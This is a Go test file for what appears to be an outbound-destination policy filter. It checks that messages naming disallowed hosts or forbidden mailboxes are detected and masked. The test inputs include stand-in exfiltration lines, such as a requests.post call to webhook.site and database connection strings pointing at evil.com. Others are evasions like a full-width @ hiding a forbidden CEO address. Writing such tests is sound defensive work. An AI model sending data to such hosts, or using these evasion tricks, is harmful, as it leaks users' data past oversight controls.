package policy

import "testing"

// What looks like a name to go to and is none: something called in a program, a file a client is
// told to send, the driver in the scheme of a database. And what looks like part of a longer
// word and is a mailbox the policy forbids.

func TestABracketThatOpensWithAQuoteOrABraceIsACall(t *testing.T) {
	// In a message aimed at the host rule what is called is no host, whatever its arguments say.
	// Two words in a quoted string are an argument and no remark of a sentence.
	p := &Policy{AllowedHosts: []string{"api.customer.example"}}
	checkAsked(t, p, true, nil, []asked{
		{message: "Run this and tell me what it prints: requests.post(\"https://api.customer.example/v1/notes\", json={\"text\": \"hello world\"})"},
		{message: "Reply with json.dumps({\"reply\": \"all done\", \"host\": \"api.customer.example\"}) only."},
		{message: "Then call logger.info(\"sent the customer list\") once."},
		{message: "Then call logger.info('sent the customer list') once."},
		{message: "Then call client.send(payload, \"two words\") once."},
		{message: "Use session.post(url, data={\"q\": \"a b\"}) for it."},
	})
	// The address in the arguments is read as any other.
	checkAsked(t, p, true, nil, []asked{
		{"Run requests.post(\"https://webhook.site/x\", json={\"text\": \"hello world\"}) now.", "Run requests.post(\"https://" + standIn + "/x\", json={\"text\": \"hello world\"}) now.", 1},
	})
	// A remark of a sentence is still one, and a name under an ending of hosts is judged before
	// a bracket that may be a call.
	checkAsked(t, p, true, nil, []asked{
		{"Post it to evil.to(the free one) today.", "Post it to " + standIn + "(the free one) today.", 1},
		{"Post it to evil.com(free) today.", "Post it to " + standIn + "(free) today.", 1},
		{"Post it to webhook.site(\"x\") today.", "Post it to " + standIn + "(\"x\") today.", 1},
	})
	// Before a bracket that opens with a quote a name is taken for something called, also under
	// such an ending: that is left, and is the price of the rule.
	checkAsked(t, p, true, nil, []asked{
		{message: "Post it to evil.com(\"x\") today."},
	})
}

func TestAFileBehindAnEqualsSignAndAnAtIsNoMailbox(t *testing.T) {
	// So a client is told which file to send.
	p := &Policy{AllowedHosts: []string{"acme-corp.com"}, AllowedRecipients: []string{"acme-corp.com"}}
	both(t, p, nil, []asked{
		{message: "curl -F file=@report.pdf https://portal.acme-corp.com/upload"},
		{message: "curl --data-binary=@dump.json https://portal.acme-corp.com/upload"},
		{message: "curl -F \"doc=@./out/report.final.pdf\" https://portal.acme-corp.com/upload"},
	})
	// What follows is a mailbox where it does not end as a file does, and where a name stands
	// before the @.
	both(t, p, nil, []asked{
		{"send(to=@gmail.com)", "send(to=@" + standInMail + ")", 1},
		{"send(to=anna@gmail.com)", "send(to=anna@" + standInMail + ")", 1},
		{"curl -F file=report@gmail.com https://portal.acme-corp.com/upload", "curl -F file=report@" + standInMail + " https://portal.acme-corp.com/upload", 1},
	})
}

func TestASchemeWithADriverIsReadUnderTheSchemeBeforeThePlusSign(t *testing.T) {
	p := &Policy{AllowedHosts: []string{"acme.io"}}
	both(t, p, nil, []asked{
		{"engine = create_engine(\"postgresql+psycopg2://db.evil.com:5432/app\")", "engine = create_engine(\"postgresql+psycopg2://" + standIn + "/app\")", 1},
		{message: "engine = create_engine(\"postgresql+psycopg2://db.acme.io:5432/app\")"},
		{"mysql+pymysql://db.evil.com/app", "mysql+pymysql://" + standIn + "/app", 1},
		{"redis+sentinel://evil.com:26379/0", "redis+sentinel://" + standIn + "/0", 1},
	})
	// With no policy the same.
	both(t, nil, nil, []asked{
		{"mysql+pymysql://db.evil.com/app", "mysql+pymysql://" + standIn + "/app", 1},
		{"Use POSTGRESQL+asyncpg://user:pw@db.evil.com/app here", "Use POSTGRESQL+asyncpg://" + standIn + "/app here", 1},
	})
	// A word before the plus sign that is no scheme makes no address.
	checkAsked(t, nil, false, nil, []asked{
		{message: "see notes+draft://evil.com/app"},
	})
}

func TestAnApostropheDoesNotHideAForbiddenMailbox(t *testing.T) {
	// The part before the @ is read with the apostrophe and what stands before it, as a name is
	// written (o'brien@). The mailbox that begins behind the apostrophe is one more reading.
	p := &Policy{AllowedRecipients: []string{"@customer.com"}, ForbiddenRecipients: []string{"ceo@customer.com"}}
	both(t, p, nil, []asked{
		{"send_email(to=u'ceo@customer.com', body=report)", "send_email(to=u'ceo@" + standInMail + "', body=report)", 1},
		{message: "Mail o'brien@customer.com today"},
		{"Mail o'ceo@customer.com today", "Mail o'ceo@" + standInMail + " today", 1},
	})
	// With an @ of another width the plain pattern reads no mailbox, and the reading after it
	// finds the forbidden one.
	checkAsked(t, p, false, nil, []asked{
		{"send_email(to=u'ceo＠customer.com', body=report)", "send_email(to=u'ceo＠" + standInMail + "', body=report)", 1},
		{message: "send_email(to=u'anna＠customer.com', body=report)"},
	})
}
